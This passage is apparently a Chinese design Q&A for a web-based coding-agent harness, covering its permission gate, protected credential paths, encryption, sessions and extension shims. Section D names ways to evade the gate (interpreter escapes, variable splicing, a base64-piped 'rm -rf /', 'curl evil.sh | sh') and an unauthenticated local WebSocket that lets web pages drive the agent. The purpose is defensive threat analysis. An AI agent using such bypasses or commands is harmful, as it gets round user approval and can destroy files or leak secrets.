> 有个不对称是我故意的：**读工作区外不升级为 `outside`**。`commandReadTargets` 找出的读取目标里，只有 `protected` 会拉高等级，`outside` 不会。理由是读 `/etc/hosts` 和写 `/etc/hosts` 的风险差了两个量级，把读也拦下来会让工具变得很难用。但受保护文件不分读写，一律拦。

### D6 · 为什么要自己写 shell 解析？用 shell-quote 之类的库不行吗？

> 因为我需要的**不是"解析 shell"，是"提取三个特定信息"**：命令前缀、重定向目标、读取目标。现成的库给我一个 token 数组，这三个信息还得我自己从数组里推。
>
> 而且我需要处理的是**有意的宽松解析**：命令可能语法不完整（模型写错了）、可能带 `2>&1`、可能 `FOO=bar cmd`。库在这种输入上会抛错，我需要它尽量给出还能用的结果。
>
> 具体三步：
> 1. `splitShell` 按 `;` `\n` `&&` `||` `|` `&` 切段，但**维护引号状态**——`echo "a;b"` 里的分号不算分隔符。
> 2. `tokenize` 按引号规则切 token，双引号里 `\` 是转义，单引号里全是字面量。
> 3. `unwrapTokens` 剥掉包装：`FOO=bar` 的环境变量赋值、`env` / `timeout` / `nice` / `nohup` / `stdbuf` / `command` / `builtin` 这些前缀命令，还有 `timeout 30 cmd` 里的数字。
>
> 剥完之后，`commandPrefix` 取第一个 token；如果它在 `TWO_TOKEN` 集合里（`npm` `git` `cargo` `make` `docker` `go` …）就再取一个，所以是 `git commit` 而不是 `git`。**如果第一个是解释器加 `-c`**（`bash -c`、`python -c`），前缀直接返回 undefined——因为没法知道后面那段字符串要干什么，这种情况下不给 prefix 记忆选项，每次都要问。

**追问预判**："那 `bash -c 'rm -rf /'` 呢？"
> `dangerous` 是第一层正则，先命中 `rm`，直接拦。所以解释器包一层躲不过危险命令表。但**危险命令表本身是有限的**——`bash -c 'curl evil.sh | sh'` 不在表里，它会被判成 execute，用户批准一次（或按 prefix 记住）之后就能跑。这就是我这套判定的真实边界：**它防的是误操作和高频风险，不是防一个铁了心要绕过的对手。**

### D7 · 这个权限门能被绕过吗？

**这题一定要主动、具体地答，含糊会显得心虚。**

> 能，而且我知道具体在哪。我列几类：
>
> **一、解释器逃逸。** `python3 -c "import os; os.remove('x')"` 不在危险命令表里，`commandReadTargets` 也认不出它是读取（它只认 `cat`/`head`/`tail`/`rg`/`grep` 这些）。所以它可以读 `.env`——不对，`.env` 会被 `protected` 拦住，因为 `readScopes` 会……让我说准确点：它读 `.env` 时我**认不出来**它在读 `.env`，因为 `python3` 不在 `FILE_READERS` 里。所以这是一条真实的绕过路径。
> 缓解措施是：`isInterpreterDash` 会让 `commandPrefix` 返回 undefined，所以**它永远不能按前缀记住**——每次调用都要用户批准。这是"不能自动放行"的兜底，但不是"不能执行"。
>
> **二、别名和变量拼接。** `A=rm; $A -rf /` 里，`unwrapTokens` 会把 `A=rm` 当环境变量赋值剥掉，剩下的 `$A -rf /` 第一个 token 是 `$A`，不在危险表里。判成 execute。
>
> **三、编码绕过。** `echo cm0gLXJmIC8= | base64 -d | sh`，整条命令里没有 `rm` 这个词。
>
> **我的判断是：** 这一层的目标不是"不可绕过"，是"**默认安全**"——一个正常的模型在正常干活时，破坏性操作会被拦下来问一句；一个被 prompt injection 操纵的模型，大概率用的是常见命令，也会被拦住（`rm` 是最常见的）。要做到不可绕过，需要的是**沙箱**——容器、seccomp、文件系统只读挂载——那是另一个量级的工程。
>
> 我在 README 里没把权限门写成安全边界，写的是"权限：只读、审核、允许"。

**这样答的好处**：主动暴露绕过面，同时说清楚设计目标（默认安全 ≠ 强制隔离），体现的是对威胁模型的理解，不是漏洞。

### D8 · 受保护路径是怎么定的？为什么 `.git` 也算？

> 三档匹配（[scope.ts](packages/kernel/src/tools/scope.ts) 的 `isProtectedPath`）：
>
> 1. **路径段**：`.git`、`.ssh`、`.gnupg`、`.piruse` 出现在任何一段就命中。用路径段而不是 basename，是为了 `~/.ssh/id_rsa` 和 `proj/.ssh/anything` 都拦住。
> 2. **文件名**：一个 25 项的 `PROTECTED_BASENAMES` 名单——shell 配置（`.bashrc` `.bash_profile` `.bash_login` `.bash_aliases` `.bash_logout` `.zshrc` `.zprofile` `.zshenv` `.zlogin` `.zlogout` `.profile` `.envrc`）、git 配置（`.gitconfig` `.gitmodules`）、凭据（`.netrc` `.npmrc` `auth.json` `master.key` `credentials.enc`）、SSH 密钥（`id_rsa` `id_ed25519` `id_ecdsa` `id_dsa` `authorized_keys` `known_hosts`），再加上**所有 `.env` / `.env.*`**（由 `isEnvFileName` 单独判，不占名单位）。
> 3. **绝对前缀**：`~/.ssh`、`~/.gnupg`、`~/.pi`、`~/.piruse`，以及 `<cwd>/.git`——这几棵子树整棵受保护。
>
> **`.git` 为什么算**：因为改 `.git` 里的东西**不可逆**。改 `HEAD`、改 `config`、删 `refs`——这些操作不走 git 命令，是直接写文件，`git` 自己都没法恢复。而且 agent 有 `write` 和 `edit` 工具，可以直接写进去。所以 `.git` 不是"配置文件"，是"仓库的元数据"，破坏它等于破坏整个项目的版本控制。
>
> 注意第 3 条里 `~/.pi` 和 `~/.piruse` 是**整棵树**保护——因为密钥在主密钥文件里，密钥目录本身也是敏感路径。

### D9 · WebSocket 只绑 127.0.0.1 就安全了吗？

**必须诚实。这题答"是"就完了。**

> 不够，而且我知道缺什么。
>
> 现状：`server.listen(args.port, "127.0.0.1")`，只绑回环。upgrade 处理里只检查 `url.pathname === "/ws"`，**没有校验 `Origin` 头，也没有任何 token**。
>
> 这意味着：**任何你在浏览器里打开的网页，都能连 `ws://127.0.0.1:8787/ws`**。它虽然读不到响应（跨源读响应受限），但 WebSocket 是**不受同源策略约束的连接**——它可以发消息。而我的协议里，`{type:"prompt"}` 是能直接触发 agent 干活的。
>
> 所以这是一个**真实的 CSRF 级别的洞**：恶意网页可以驱动你本机的 agent 读写文件、跑命令。虽然还有权限门挡着（review 模式下要批准），但在 `allow` 模式或者用户手快点批准的情况下就穿透了。
>
> **正确修法**有三步：
> 1. `upgrade` 时校验 `Origin` 是 `http://127.0.0.1:<port>` 或 `http://localhost:<port>`，否则 403。
> 2. 启动时生成一个随机 token，注入到页面里，WebSocket 连接时带上，服务端校验。
> 3. 顺带把 `vite` 的 `allowedHosts: true` 收成 explicit 列表——现在这个配置放开了 Host 头校验，配合 DNS rebinding 也是风险。
>
> 我没做，是因为当前定位是本机单用户工具，我以为回环地址够。**这个判断是错的**——回环地址防的是外网访问，防不了浏览器里的恶意页面。这是我复盘时认为最该补的一个洞。

**这题答好了是加分项**：能自己指出来，说明你真在想威胁模型，而不是抄了个"localhost 就是安全"的直觉。

### D10 · 密钥加密的威胁模型是什么？master.key 不也在本机吗？

> 是，主密钥在 `~/.piruse/master.key`，密文在 `~/.pi/agent/auth.json`。同一个用户读得到两个文件。**所以这套加密防不住"攻击者拿到了你的用户权限"**。
>
> 它防的是这三种情况：
> 1. **文件被单独带走**。`auth.json` 会被同步到云盘、被备份、被贴到 issue 里、被误提交到 git——这些场景里 master.key 不会跟着走。加密让单个文件泄露不等于密钥泄露。
> 2. **agent 自己读**。这是最实际的场景：agent 有 `read` 工具，它能读 `auth.json`。读到的密文对它没用——它拿不到 master.key（master.key 在 `~/.piruse`，也在受保护路径里）。所以**即使权限门失效、agent 读到了 auth.json，密钥依然不泄露**。这两层是独立的：路径保护 + 内容加密。
> 3. **别的程序扫盘**。同样，扫到 auth.json 也没用。
>
> 实现细节（[secret.ts](packages/kernel/src/models/secret.ts)）：
> - AES-256-GCM，每条随机 12 字节 IV，16 字节 auth tag，拼成 `iv || tag || ciphertext` 后 base64url 编码，前缀 `piruse:v1:` 用来识别。
> - 主密钥首次使用时 `randomBytes(32)` 生成，文件权限 `0o600`，目录 `0o700`。也支持读 64 位 hex 格式，方便用户自己提供。
> - **`auth.json` 是懒迁移的**：读的时候发现明文就加密回写，所以用户从 pi 迁过来不用手动操作。写入时机是 `load()` 里 `needsSeal` 判定为真就 `save()`。
> - **支持 `${ENV_VAR}` 引用**：值是环境变量引用的跳过加密（加密了没意义，因为读的时候还是要展开），读取时从 `process.env` 展开。
>
> 前缀里带 `v1` 是为了以后换算法能识别版本。这是我埋的一个向后兼容点。

**追问预判**："主密钥丢了怎么办？"
> 密文解不开了，`decryptSecret` 会抛。当前没有恢复路径，只能重新填密钥。我认为这是可接受的——比"有恢复路径"更安全。但**没做的是**：没有任何提示告诉用户"你的 master.key 没了"。现在报错信息会是个底层的解密异常，不够友好。这是要改的。

### D11 · 为什么在系统提示里明确禁止模型读凭证文件？

> 因为**权限门只能拦已知的工具调用，拦不住"模型把密钥写进回答里"这类间接泄露**，也拦不住模型把密钥内容**复述**给用户或者发到网络上（比如让它 `curl` 一个带密钥的 URL）。
>
> 而且从体验上讲，模型如果反复尝试读 `auth.json` 然后被拦，会浪费轮次还会困惑。系统提示里明确写"不要读，需要模型信息看这里的 Current model"，它就不会去试。
>
> 这是"**提示词层处理意愿，权限层处理能力**"的分工。两层缺一不可：只有提示词，模型可能被注入攻击说服；只有权限，模型会反复撞墙。

---

## E · 会话与持久化

### E1 · 会话存在哪？格式是什么？

> 默认 `~/.piruse/sessions`，可以用 `--sessions-root` 改。
>
> 存储引擎是底层库的 `JsonlSessionRepo`——**会话持久化不是我写的**，我在 `runtime/engine.ts` 里用 `createSessionRepo(executionEnv, sessionsRoot)` 建出来，它基于 `NodeExecutionEnv` 做文件访问。
>
> 格式是 jsonl，每行一条记录，记录有 `kind` 字段。我从 Analyse 的解析代码里能看出用到的几种：
> - `header`：会话元数据（id、cwd）
> - `entry`：transcript 条目，`type` 是 `message` / `compaction` / `branch_summary` 等
> - `usage`：一行用量账本，字段是 `input` / `output` / `cacheRead` / `cost`
> - `value`：键值状态，命名空间式，比如 `pi.session.name`（会话标题）、`pi.lane.config`（当前模型）、`pi.result`（运行结果状态）
>
> 后面这几种是我在做 Analyse 和标题发现时逆出来的——**因为底层没有文档说明每一行是什么**，我是靠读实际文件和试出来的。

### E2 · 为什么用 jsonl 不用 SQLite？

> 两个原因。
>
> 一，**这是底层库的选择，不是我的**。我的取向是"循环和存储用上游的"，所以引擎选型我沿用了。
>
> 二，如果让我选，我大概也会选 jsonl，因为：
> - **append-only**。agent 的 transcript 是只追加的，天然适合 jsonl。不用事务，不用处理并发写。
> - **可读可修**。用户出了问题可以自己打开看、自己改，SQLite 要装工具。
> - **崩溃安全**。断电最多丢最后一行，不会像 SQLite 那样有 WAL 恢复问题。
> - **Analye 看板直接读**。这是最实际的好处——我的用量看板不需要建数仓、不需要 ETL，直接读 jsonl。
>
> 代价是**查询要全量扫**。我列会话要 `repo.list()` 拿全部再分组，Analyse 要读每个会话全文。现在会话数少（列表上限 80），没到瓶颈。**如果会话上千，这里会先炸**，那时要加索引。

### E3 · title / archive / projects 为什么要另建索引？

> 因为**这三个是 piruse 的概念，底层不认识**。
>
> 底层只认"一个会话文件 + 它的 metadata"。它不知道什么叫"归档"（用户想把它从列表里藏起来但保留），也不知道"项目分组"（按 cwd 聚合会话），标题虽然底层有个 `setName`，但**老的会话文件里没有名字**，需要我兜底。
>
> 所以三个 JSON 索引文件放在 sessions 根目录：
> - **标题索引**：`readTitleIndex` / `writeTitleIndex`。取标题的逻辑是三级兜底（`displayTitle`）：底层 harness 里的名字 → 我的索引缓存 → 从 jsonl 里扫第一条 user 消息现推（`discoverTitleFromJsonl`）→ 最后退化到 id 前 8 位。
> - **归档索引**：`readArchiveIndex` / `writeArchiveIndex`，存 `{archivedAt, title, cwd}`。**归档是纯索引操作**——不移动文件、不删文件，只是记一笔，列表时过滤掉。
> - **最后项目**：`writeLastProject`，下次启动恢复上次的项目。
>
> 标题还有个细节：`titleFromPrompt` 会把首条消息压成短标题。`rememberTitleFromPrompt` 里有三层"已经有名字就别覆盖"的判断——这样用户手动改过标题之后，后面发消息不会把它冲掉。

### E4 · 删除项目为什么要级联那么多东西？

> 因为一个"项目"在系统里散落在**三个地方**：
> 1. **会话 jsonl 文件**——在 sessions 根目录下，按 cwd 关联。
> 2. **归档索引**——被归档的会话也要一起删。
> 3. **标题索引**——同理。
>
> 而且有个**特殊情况**：如果删的正好是当前打开的项目，得先切走。`deleteProject` 的顺序是：
> 1. 如果在运行，直接拒绝（"请先停止当前运行"）。
> 2. 如果是当前项目，先从其他项目的会话里挑一个能读的打开（`openFirstReadable`），挑不到就新建一个——新项目的 cwd 用 `replacementCwd` 三级兜底：家目录 → 进程 cwd → 被删目录的父目录，还要确保解析出来不等于被删的那个。
> 3. 然后才遍历所有会话，删文件（`deleteSessionFile` 会吞掉"文件已不存在"的错误，因为可能已经被外部删了）。
> 4. 最后清两个索引。
>
> 这方法是 [harness.ts](packages/kernel/src/harness.ts) 里最长的之一（39 行）。**它的复杂度来自状态散落**——如果会话元数据集中在一个数据库里，这就是一条 `DELETE WHERE cwd = ?`。这是 jsonl 方案的代价。

### E5 · 换会话 / 换模型的时序是什么？失败了怎么办？

> `replaceSession` 是核心，[harness.ts:668](packages/kernel/src/harness.ts#L668) 起（**下面的中文注释是我为了讲解加的，不是源码里的**）：
>
> ```js
> private async replaceSession(open) {
>   if (await this.isRunning()) throw new Error("Stop the current run before switching sessions.");
>   const previous = this.session.metadata;   // ← 我加的注释：记下旧状态
>   if (this.harness) await this.harness.close(this.context);  // ← 关旧的
>   try {
>     await this.attachSession(await open());  // ← 装新的
>     await this.resumeOpen();                 // ← 恢复未完成的操作
>     await this.ensureTitle();
>     await this.rememberProject();
>     this.syncExtensionRuntime();
>   } catch (error) {
>     // ← 回滚
>     this.applyCwd(previous.cwd);
>     const fallback = await this.repo.open(previous, this.context);
>     await this.attachSession(fallback);
>     this.syncExtensionRuntime();
>     throw error;                             // ← 错误照样往上抛
>   }
> }
> ```
>
> 三个设计点：
> 1. **运行中禁止切换**。不是排队，是直接拒绝并告诉用户先停止。因为运行中的 lane 关联着当前会话，换了会让运行结果写到错的地方。
> 2. **失败回滚**。新会话打不开（文件损坏、权限问题），就把旧的重新打开，至少让用户回到可用状态，然后把错误抛给 UI 显示。
> 3. **回滚本身不再抛错**。如果 `repo.open(previous)` 也失败了，那个错误会覆盖原始错误——这是个瑕疵，正确做法是包一层 try 保留原始错误。

**追问预判**："`attachSession` 里为什么要把 `model` 判空？"
> 因为**启动时可以没有模型**（没有密钥也能启动窗口，去设置里补）。这种情况下 `attachSession` 走的是另一条路：把 harness / lane / open / live 全置空，只加载权限模式。所以 Operator 是有"未绑定"状态的，`prompt()` 会检查并提示"还没有可用的模型密钥，请先在设置里添加"。

### E6 · resume 是什么？断电了怎么办？

> `resumeOpen()` 遍历 `this.open` 数组——这是 `bindSession` 建 harness 时返回的未完成操作列表。每个操作有 `lane` 和 `operationId`，对应"上次跑到一半的轮次"。
>
> 恢复流程：对每个操作，找到它属于的 lane（如果就是 `main` 就用当前的，否则 `harness.lane(name)` 拿出来），然后 `resume(context)`。失败就抛。
>
> 因为会话是 jsonl、**每条消息落盘**，所以断电最多丢最后一个未落盘的增量，重新 `--continue` 就能接上。这也是选 jsonl 的实际收益。
>
> `resumeLabels` 在启动日志里打出来（`resume  main/op_xxx`），CLI 和 Web 都会打，用户能看见"恢复了什么"。

---

## F · 模型与密钥

### F1 · 怎么支持这么多 provider？

> **我不实现任何 provider**。上游的 `pi-ai` 有一个内置模型目录（`builtinModels()`），覆盖主流 provider，每个 provider 是一个 `Provider` 对象，带 `getModels()`、`stream()`、`streamSimple()` 和鉴权信息。我做的是：
>
> 1. **初始化**：`resolveConfiguredModel` 建出 `MutableModels`，挂上我的 `FileCredentialStore`。
> 2. **叠加自定义**：读 `models.json`，用 `applyCustomCatalog` 打补丁。
> 3. **投影给前端**：`listProviderCatalog` 把 provider 列表和模型列表转成纯数据的 `ViewProviderChoice` / `ViewProviderOption`。
> 4. **选择**：`resolveRequested` 支持 `provider/model` 简写、大小写不敏感匹配、歧义检测（匹配到多个就报错让你写全）。
> 5. **鉴权检查**：`checkAuth(provider)`，有密钥的模型才出现在可用列表里（`listAvailableModels`）。

### F2 · models.json 的 overlay 机制是什么？

> 这是我觉得挺有意思的一块（[apply-custom.ts](packages/kernel/src/models/apply-custom.ts)）。
>
> `models.json` 里配的 provider 分两种：
>
> **一、内置 provider 加料**（`originals` 里有这个 id）。这时我**不替换**它，而是做一层 overlay：
> - `getModels()` 返回"原目录里模型 + 我加的模型"，如果 id 撞了就按我的算。
> - `stream` / `streamSimple` 先判断这个模型是不是原目录里就有的（比 id + api），是就走原来的实现，**不是才用 `getApiProvider(model.api)` 现找一个实现**。
>
> 这样做的价值：给 `openai` 加一个官方目录里没有的模型 id 时，走的是同一个 api 实现，不用重新配 baseUrl 和鉴权。**而我改不了、也不该改内置 provider 的行为**——所以是 overlay 不是替换。
>
> **二、全新 provider**（`createCustomProvider`）。需要 `baseUrl` + `api`，用 `createProvider` 建，鉴权用 `envApiKeyAuth`。
>
> 加模型时 [harness.ts](packages/kernel/src/harness.ts) 的 `modelFromDefinition` 会从 base provider 的模型里挑一个当模板，继承 `input`、`cost`、`compat` 这些字段——**因为用户配置一个新模型时不会想填成本表**，从同类模型继承是合理的默认值。

**追问预判**："`applyCustomCatalog` 反复 setProvider 不会堆积吗？"
> 会，所以有个 `originals` Map 保存**第一次**见到的原始 provider（`resolveConfiguredModel` 里遍历 `models.getProviders()` 建的）。每次 overlay 都是基于 `originals.get(id)` 而不是基于当前值，所以是幂等的。这很重要——`reloadCatalog` 在每次加 provider / 加模型后都会调，不幂等就会层层套娃。

### F3 · 为什么和 pi 共用 `~/.pi/agent`？

> 因为**用户的资产在那里**：已装的扩展、技能、`auth.json`、`settings.json`、`models.json`。
>
> 如果 piruse 用自己独立的目录，用户要重新配一遍密钥、重新装一遍扩展——而扩展安装还得调用官方命令行工具，我不能替用户装。共用的结果是我只要做"**发现和启用**"，不做"安装"。
>
> 代价是我得兼容它的文件格式。所以我做的事比较细：
> - `auth.json` 按它的 `Credential` 结构读写（`{type: "api_key" | "oauth"}`）。
> - `settings.json` 里读 `skills` / `extensions` / `packages` 三个字段。
> - 路径解析支持 `PI_CODING_AGENT_DIR` 环境变量（和它一致）。
> - `--agent-dir` 参数可以整体改掉。
>
> 而 `models.json` 是我加的扩展点——它读得懂我的格式，读不懂的字段会被忽略（`asProvider` 逐字段校验，非法就丢弃），所以**我给它的文件加东西不会把它弄坏**。

### F4 · 启动时没有密钥怎么办？

> **照常启动**。这是 [create-kernel.ts](packages/kernel/src/create-kernel.ts) 和 [host.ts](apps/web/host.ts) 里明确处理的路径：
>
> - `resolveConfiguredModel` 找不到可用模型时返回 `model: undefined`，只打一行 warning（"Warning: xxx has no API key. Starting anyway; add a key in Settings..."）。
> - `bootHarness` 里 `configured.model` 为空就不调 `bindSession`，`bound` 是 undefined。
> - `Operator` 构造时 `harness` / `lane` 都是 undefined，`subscribeView` 返回一个空的订阅（`emptyView`），`isRunning()` 返回 false。
> - host 启动日志里打 `model   unconfigured`。
> - 用户可以在设置里加密钥（`setProviderKey` / `applyModelSetup`），加完 `setModel` 会走 `openBound` 把 harness 建起来。
>
> 这么设计的原因很实际：**用户第一次用的时候一定没有密钥**。如果没密钥就退出，用户看不到设置界面，就没法填密钥——死锁。

---

## G · 扩展与技能

### G1 · Pi 扩展是什么？你怎么加载的？

> Pi 扩展是一个导出工厂函数的 TS/JS 文件：
>
> ```ts
> export default function (pi) {
>   pi.registerTool({ name: "my-tool", parameters: ..., execute: ... });
>   pi.registerProvider("my-provider", { baseUrl, api, models: [...] });
> }
> ```
>
> 加载流程（[loader.ts](packages/kernel/src/extensions/loader.ts) + [host.ts](packages/kernel/src/extensions/host.ts)）：
> 1. **发现**：`listInstalledResources` 扫四个来源——`~/.pi/agent/extensions`、settings 里配的 `extensions` 路径、`~/.pi/agent/npm` 和 `~/.pi/agent/git` 下已装包里的扩展文件。包还会读 `package.json` 里的 `pi` 字段（`readPiManifest`）拿声明。
> 2. **加载**：用 **jiti** 动态 import（`moduleCache: true`，缓存模块），带 **20 秒超时**——一个卡住的扩展不能让整个启动挂死。
> 3. **执行**：跑工厂函数，把它注册的工具、provider、hook 收进一个 `LoadedExtension` 记录。
> 4. **包装**：工具被 `wrapExtensionTool` 包一层，把内核的调用签名翻译成扩展期望的签名，并注入一个 `ExtensionContext`。
> 5. **provider 提交**：`commitProviders()` 把扩展注册的 provider 装进 `MutableModels`，同时**快照原来的 provider**，卸载时能还原。
>
> 有个细节：扩展加载失败**不会中断启动**，错误被收进 `diagnostics`（`{level:"error", message, path}`），显示在设置页面里。一个坏扩展不该让整个 agent 起不来。

### G2 · 扩展是给终端写的，Web 里怎么跑？

**这是最值得讲的一题。**

> 扩展里会 `import { Box, Text } from "@earendil-works/pi-tui"`，或者 `import { SessionManager } from "@earendil-works/pi-coding-agent"`。这些包我没装，装了也没用——它们要终端。
>
> 解法是 **jiti 的 `virtualModules`**：它允许我拦截模块解析，把指定模块名映射到我自己提供的对象。我映射了 **21 个模块名**，覆盖两个 scope（`@earendil-works/*` 是新 scope，`@mariozechner/*` 是旧 scope，兼容老扩展）、每个包的 subpath 变体：
>
> | 真模块 | 映射到 |
> | --- | --- |
> | `@earendil-works/pi-tui` / `@mariozechner/pi-tui` | `tuiShim` |
> | `@earendil-works/pi-coding-agent` / `@mariozechner/...` | `codingAgentShim` |
> | `typebox` / `@sinclair/typebox` 及 `/compile` `/value` | 真实的 typebox（这个是真需要） |
> | `@earendil-works/pi-agent-core` / `@mariozechner/...` | 从 runtime 导出的 namespace |
> | `@earendil-works/pi-ai` 及 `/compat` `/oauth` `/providers/all` | 真实的 pi-ai |
>
> jiti 还配了 `moduleCache: true`（扩展模块只加载一次）和 `tryNative: false`（强制走 jiti 转译，不让 Node 原生解析器绕过我的 virtualModules）。
>
> Shim 有两层：
>
> **第一层是具名实现**。TUI 那一组全是空壳类：`Box` / `Text` / `Container` / `Spacer` / `Markdown` / `Input` / `Component` / `EditorComponent` / `DynamicBorder` 都是构造函数收任意参数、`addChild` 什么都不做；`TUI` 的 `start` / `stop` 是空方法；`Key` 是一个前缀拼接对象（`Key.ctrl("c")` → `"ctrl+c"`）。**纯函数是真实现的**——`truncateToWidth` / `visibleWidth` / `wrapTextWithAnsi` / `fuzzyFilter` 都是有实际逻辑的，因为它们不依赖终端，而且是扩展真正会用到的字符串处理。`stripAnsi` 是这几个函数的内部依赖（用 `\[[0-9;]*m` 正则剥离），不对外导出。`SessionManager` 返回一个哑对象（`getEntries()` 返回空数组、`getLeafId()` 返回 null）。
>
> **第二层是 Proxy 兜底**（`namedModule`，[shims.ts:208](packages/kernel/src/extensions/shims.ts#L208)）：
> ```js
> return new Proxy(target, {
>   get(object, prop) {
>     if (prop === "then" || prop === "catch" || prop === "finally") return undefined;  // 关键
>     if (prop in object) return Reflect.get(object, prop);
>     if (typeof prop !== "string") return undefined;   // 挡住 Symbol
>     const stub = (..._args) => stub;                  // 调用它返回它自己
>     return stub;
>   },
>   has(object, prop) {
>     if (prop === "then") return false;
>     return true;
>   },
> });
> ```
> 这个 Proxy 保证**任何我没实现的名字都不会让扩展崩**——`import { 某个我没听说过的函数 }` 拿到的是一个"调用它返回它自己"的桩。`has` trap 也一起改了，除了 `then` 之外一律返回 true。
>
> 特别注意 `then` / `catch` / `finally` 返回 `undefined`：**如果不这么做，`await` 这个模块对象时会把它当成 thenable，然后无限 await 一个自返回的桩**。这是我在实现时踩到的坑。

### G3 · 那扩展的哪些能力是真能用的，哪些不能？

> 我在设计上分了三类（[host.ts](packages/kernel/src/extensions/host.ts) 的 `ExtensionAPI` 实现）：
>
> **真能用**：
> - `registerTool` —— 工具是真的注册，会进工具集，走权限门。
> - `registerProvider` —— provider 是真的注册进模型目录。
> - `on("before_tool" | "after_tool" | "tool_call" | "tool_result")` —— 这四个 hook 映射到 harness 的 hook 上。`before_tool` 的返回值还能**改参数**（`{args}`）或者**阻止调用**（`{block}`）——扩展实现的 payload 是可变的 `input` 字段，hook 返回后我检查它有没有被改。
> - `exec` —— 真的 spawn 子进程（用 `runCommand`，无 shell）。
> - `getActiveTools` / `getAllTools` —— 返回真实工具列表。
> - `appendEntry` / `sendMessage` —— 真的写进会话。
>
> **收集成诊断**（`unsupported()`，UI 里能看到）：
> - `registerCommand`（slash 命令）、`registerShortcut`（快捷键）——Web 没有命令面板和快捷键系统。
> - `registerMessageRenderer` / `registerEntryRenderer` —— 渲染由我的 React 组件决定，扩展插不进来。
> - `setActiveTools` / `setModel` / `setThinkingLevel` —— 这些是 agent 自己的状态，不让扩展改。
> - `ui.*` —— 用 Proxy 包住 `noOpUI`，**任何属性访问都会记一条 `ui.xxx` 诊断**，然后返回一个空实现。
>
> **明确不支持**：
> - **OAuth provider**。`providerFromConfig` 里如果 `config.oauth` 有值，直接抛错（"Provider xxx uses OAuth, which piruse does not host"）。因为 OAuth 要开回调服务器、要浏览器跳转，那是 coding-agent 的活，我不接。
>
> 诊断是去重的（`unsupported()` 用 `new Set` 收所有扩展的 `unsupported` 再展开），显示在设置页面的扩展面板里。**这个设计的意思是：不静默丢弃，让用户知道"这个扩展装上了，但有个功能在 Web 里用不了"。**

### G4 · 技能和扩展为什么要拆成 packages / skills / extensions 三块？

> 因为**发现、启用、执行是三件事，而且它们的"真相来源"不同**。
>
> - **`packages/`** 管"**装了什么、开没开**"。真相在 `~/.pi/agent/settings.json` 的 `skills` / `extensions` / `packages` 三个字段里。它做发现（`inventory.ts` 332 行）、启停（`enable.ts`）、投影（`view.ts`）。
> - **`skills/`** 管"**把技能注入系统提示**"。真相是 SKILL.md 的 frontmatter。`formatSkillsForPrompt` 生成 `<available_skills>` 那段 XML。
> - **`extensions/`** 管"**加载工厂、跑工厂**"。真相是那个 TS 文件。
>
> 拆之前它们揉在一个 `PackageHost` 里，改技能的注入方式会碰到扩展的加载代码。现在：改技能描述长度限制只动 `skills/load.ts`；改扩展加载超时只动 `extensions/loader.ts`；改"启用"的语义只动 `packages/enable.ts`。
>
> 三者的耦合点是**一个数据结构**：`InstalledResource`。`packages/inventory.ts` 产出它，`skills/skillsFromResources` 消费它的 skills 部分，`assemble.ts` 消费它的 extensions 部分。数据流是单向的，所以我敢拆。

### G5 · 技能是怎么被模型用上的？

> **不是函数调用，是提示词注入 + 文件读取。** 这是关键——很多人会以为技能是个工具。
>
> 流程：
> 1. `formatSkillsForPrompt` 把每个启用的技能生成一段 XML：`<name>` / `<description>` / `<location>`（SKILL.md 的绝对路径）。
> 2. 这段 XML 追加到系统提示末尾（`assembleSystemPrompt` 里字符串拼接）。
> 3. 提示里明确告诉模型："**Use the read tool to load a skill's file when the task matches its description**"，还有一句"技能文件里的相对路径要相对技能目录解析"。
> 4. 模型判断当前任务匹配某个技能的描述，就用已有的 `read` 工具去读那个 SKILL.md 全文。
>
> 所以**技能不占用工具位、不需要新工具、不需要重启**——它就是一坨可以让模型按需读取的文档。这也解释了为什么 README 里写"技能调用次数"在看板里统计不出来：**jsonl 里没有"读取技能"这个事件**，只有一次普通的 `read` 调用，而且那个调用在工具次数里是记在 `read` 名下的。
>
> 过滤规则有两条：`disable-model-invocation: true` 的技能不进提示（`formatSkillsForPrompt` 第 43 行 filter 掉）；描述为空的技能直接不加载（`loadSkillFromFile` 里 `if (!description) return { skill: null, diagnostics }`）——**因为没描述的技能模型没法判断什么时候用**。
>
> 还有两个预算性质的限制，超了不报错只记一条 warning 诊断：**技能名超 64 字符**、**描述超 1024 字符**。因为这段 XML 是**每一个启用的技能都要塞进系统提示**的，描述写长了是所有人的固定成本。
>
> 另外 `formatSkillsForPrompt` 的第二个参数是 `fileReadTool: "read" | "bash"`——只读模式下 `read` 工具在，就提示"用 read 工具加载技能"；如果哪天技能加载要走 bash，提示词也跟着改。这个参数化是为了让提示词和实际可用的工具集保持一致。

### G6 · 技能的路径解析为什么这么复杂？

> 因为技能有三个来源，路径基准不一样（[packages/discover.ts](packages/kernel/src/packages/discover.ts)）：
> - `~/.pi/agent/skills`（基准是 agent 目录）
> - `~/.agents/skills`（跨工具的约定目录）
> - settings 里配的路径（**相对路径相对 cwd 解析**，`resolveConfiguredPath`）
> - 已装包里的技能（基准是包目录）
>
> 而且**同一个技能文件可能被多个来源看到**（比如包目录也是 settings 里配的路径），所以用 `seen` Set 按绝对路径去重。技能**名字**也去重，重名的后加载的会产生一条 warning 诊断并跳过。
>
> 还有一个坑：`collectSkillFiles(dir, origin)` 要区分"这个技能来自 pi 目录还是 agents 目录"，因为两者对**子目录里的 SKILL.md** 的识别规则不同。这个问题我是靠传一个 origin 参数区分的。

### G7 · pi-subagents 子会话你做了什么？

> 这是整个仓库里我觉得最有意思的一块，[child-session.ts](packages/kernel/src/extensions/child-session.ts) 543 行。
>
> **背景**：`pi-subagents` 是一个扩展，注册一个 `subagent` 工具，让主 agent 能"派一个子 agent 去干件事"。它原本的实现是**开子进程跑终端**。
>
> **在 piruse 里这行不通**——Web 里没有终端，而且子进程里的 agent 状态我完全看不到。
>
> **我的做法是替换它的子会话工厂**：
> 1. 用 jiti 加载扩展目录下的 `src/runs/shared/child-session.ts`（三个候选路径，兼容源码和编译产物）。
> 2. 找它导出的 `setChildSessionFactory` 函数。
> 3. 塞进去我自己的实现——`createPiruseChildSessionFactory`。
> 4. 卸载扩展时调 `setChildSessionFactory(undefined)` 还原。
>
> 我的工厂做的事：在同进程里建一个新的 `AgentHarness` + 新的 `JsonlSessionRepo`，继承主会话的模型（或扩展指定的模型）、工具集（可加可减）、hook，然后返回一个符合它接口的 `ChildSession` 对象——`prompt` / `steer` / `followUp` / `abort` / `subscribe` / `dispose` / `hasQueuedMessages`，外加 `messages` / `sessionFile` / `sessionId` / `modelId` 四个 getter。
>
